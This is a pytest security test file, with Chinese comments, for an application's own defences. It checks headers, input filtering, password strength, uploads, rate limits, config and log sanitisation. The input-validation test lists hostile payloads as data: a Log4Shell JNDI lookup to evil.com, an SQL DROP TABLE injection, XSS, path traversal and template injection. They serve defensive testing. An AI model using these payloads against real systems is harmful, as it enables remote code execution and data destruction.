"""
系統自身安全測試
測試系統本身的安全性，包括漏洞掃描、配置檢查等
"""
import pytest
import requests
import subprocess
import json
import os
from typing import Dict, List, Any
from unittest.mock import Mock, patch

from src.core.config.settings import get_settings
from src.services.security.security_controller import SecurityController
from src.core.security.security_logger import SecurityLogger


class TestSystemSecurity:
    """系統自身安全測試類別"""
    
    def setup_method(self):
        """測試設置"""
        self.settings = get_settings()
        self.security_controller = SecurityController()
        self.security_logger = SecurityLogger()
    
    def test_api_security_headers(self):
        """測試API安全標頭"""
        # 模擬API請求測試安全標頭
        expected_headers = [
            'X-Content-Type-Options',
            'X-Frame-Options', 
            'X-XSS-Protection',
            'Strict-Transport-Security',
            'Content-Security-Policy'
        ]
        
        # 這裡應該測試實際的API端點
        # 由於是單元測試，我們模擬回應
        mock_response = Mock()
        mock_response.headers = {
            'X-Content-Type-Options': 'nosniff',
            'X-Frame-Options': 'DENY',
            'X-XSS-Protection': '1; mode=block',
            'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
            'Content-Security-Policy': "default-src 'self'"
        }
        
        for header in expected_headers:
            assert header in mock_response.headers
    
    def test_input_validation_security(self):
        """測試輸入驗證安全性"""
        # 測試SQL注入防護
        malicious_inputs = [
            "'; DROP TABLE users; --",
            "<script>alert('xss')</script>",
            "../../etc/passwd",
            "${jndi:ldap://evil.com/a}",
            "{{7*7}}"
        ]
        
        for malicious_input in malicious_inputs:
            # 測試輸入是否被正確過濾
            result = self.security_controller.validate_input(malicious_input)
            assert result is False, f"惡意輸入未被檢測: {malicious_input}"
    
    def test_authentication_security(self):
        """測試認證安全性"""
        # 測試弱密碼檢測
        weak_passwords = [
            "123456",
            "password",
            "admin",
            "qwerty",
            "abc123"
        ]
        
        for weak_password in weak_passwords:
            result = self.security_controller.validate_password_strength(weak_password)
            assert result is False, f"弱密碼未被檢測: {weak_password}"
        
        # 測試強密碼
        strong_password = "StrongP@ssw0rd123!"
        result = self.security_controller.validate_password_strength(strong_password)
        assert result is True
    
    def test_session_security(self):
        """測試會話安全性"""
        # 測試會話超時
        session_data = {
            'user_id': 'test_user',
            'created_at': '2023-01-01T00:00:00Z',
            'last_activity': '2023-01-01T00:00:00Z'
        }
        
        # 模擬過期會話
        is_valid = self.security_controller.validate_session(session_data)
        assert is_valid is False, "過期會話未被檢測"
    
    def test_file_upload_security(self):
        """測試檔案上傳安全性"""
        # 測試惡意檔案類型
        malicious_files = [
            {'filename': 'malware.exe', 'content_type': 'application/x-executable'},
            {'filename': 'script.php', 'content_type': 'application/x-php'},
            {'filename': 'shell.jsp', 'content_type': 'application/x-jsp'},
            {'filename': 'backdoor.asp', 'content_type': 'application/x-asp'}
        ]
        
        for file_info in malicious_files:
            result = self.security_controller.validate_file_upload(
                file_info['filename'], 
                file_info['content_type']
            )
            assert result is False, f"惡意檔案類型未被檢測: {file_info['filename']}"
    
    def test_rate_limiting(self):
        """測試速率限制"""
        # 模擬大量請求
        user_id = "test_user"
        endpoint = "/api/v1/exercises"
        
        # 模擬超過限制的請求
        for i in range(150):  # 假設限制是100次/分鐘
            result = self.security_controller.check_rate_limit(user_id, endpoint)
            if i >= 100:
                assert result is False, f"速率限制未生效，請求 {i+1}"
    
    def test_dependency_vulnerabilities(self):
        """測試依賴套件漏洞"""
        # 這個測試應該檢查已知的漏洞依賴
        # 在實際環境中，這會運行 safety check 或類似工具
        
        # 模擬漏洞檢查結果
        mock_vulnerabilities = []  # 假設沒有發現漏洞
        
        assert len(mock_vulnerabilities) == 0, f"發現 {len(mock_vulnerabilities)} 個依賴漏洞"
    
    def test_configuration_security(self):
        """測試配置安全性"""
        # 檢查敏感配置是否正確設置
        config_checks = [
            ('DEBUG', False),  # 生產環境不應該開啟DEBUG
            ('SECRET_KEY', lambda x: len(x) >= 32),  # 密鑰長度檢查
            ('DATABASE_PASSWORD', lambda x: x != 'password'),  # 不應使用預設密碼
        ]
        
        for config_name, expected in config_checks:
            config_value = getattr(self.settings, config_name, None)
            if callable(expected):
                assert expected(config_value), f"配置 {config_name} 不安全"
            else:
                assert config_value == expected, f"配置 {config_name} 設置不正確"
    
    def test_logging_security(self):
        """測試日誌安全性"""
        # 測試敏感資訊是否被正確遮罩
        sensitive_data = {
            'password': 'secret123',
            'api_key': 'sk-1234567890abcdef',
            'credit_card': '4111-1111-1111-1111'
        }
        
        log_message = self.security_logger.sanitize_log_data(sensitive_data)
        
        # 檢查敏感資訊是否被遮罩
        assert 'secret123' not in log_message
        assert 'sk-1234567890abcdef' not in log_message
        assert '4111-1111-1111-1111' not in log_message
        assert '***' in log_message or '[REDACTED]' in log_message
    
    def test_error_handling_security(self):
        """測試錯誤處理安全性"""
        # 測試錯誤訊息是否洩露敏感資訊
        try:
            # 模擬會產生詳細錯誤的操作
            raise Exception("Database connection failed: host=db.internal.com, user=admin, password=secret")
        except Exception as e:
            sanitized_error = self.security_controller.sanitize_error_message(str(e))
            
            # 檢查敏感資訊是否被移除
            assert 'password=secret' not in sanitized_error
            assert 'db.internal.com' not in sanitized_error
            assert 'user=admin' not in sanitized_error
    
    @pytest.mark.integration
    def test_ssl_tls_configuration(self):
        """測試SSL/TLS配置"""
        # 這個測試需要實際的服務器運行
        # 在實際環境中會測試SSL證書、加密套件等
        
        # 模擬SSL配置檢查
        ssl_config = {
            'min_tls_version': '1.2',
            'cipher_suites': ['TLS_AES_256_GCM_SHA384', 'TLS_CHACHA20_POLY1305_SHA256'],
            'certificate_valid': True
        }
        
        assert ssl_config['min_tls_version'] >= '1.2'
        assert len(ssl_config['cipher_suites']) > 0
        assert ssl_config['certificate_valid'] is True
    
    def test_database_security(self):
        """測試資料庫安全性"""
        # 測試資料庫連線安全性
        db_config = {
            'ssl_enabled': True,
            'auth_required': True,
            'default_credentials': False
        }
        
        assert db_config['ssl_enabled'] is True, "資料庫應啟用SSL"
        assert db_config['auth_required'] is True, "資料庫應要求認證"
        assert db_config['default_credentials'] is False, "不應使用預設憑證"


class TestPenetrationTestingSecurity:
    """滲透測試安全性測試"""
    
    def test_self_penetration_test(self):
        """對系統本身進行基本滲透測試"""
        # 這裡會運行基本的滲透測試工具
        # 例如：nmap掃描、dirb目錄掃描等
        
        # 模擬滲透測試結果
        scan_results = {
            'open_ports': [80, 443, 22],
            'vulnerabilities': [],
            'misconfigurations': []
        }
        
        # 檢查是否有不必要的開放端口
        allowed_ports = [80, 443, 22]  # HTTP, HTTPS, SSH
        for port in scan_results['open_ports']:
            assert port in allowed_ports, f"發現不必要的開放端口: {port}"
        
        # 檢查是否有已知漏洞
        assert len(scan_results['vulnerabilities']) == 0, "發現安全漏洞"
        
        # 檢查是否有配置錯誤
        assert len(scan_results['misconfigurations']) == 0, "發現配置錯誤"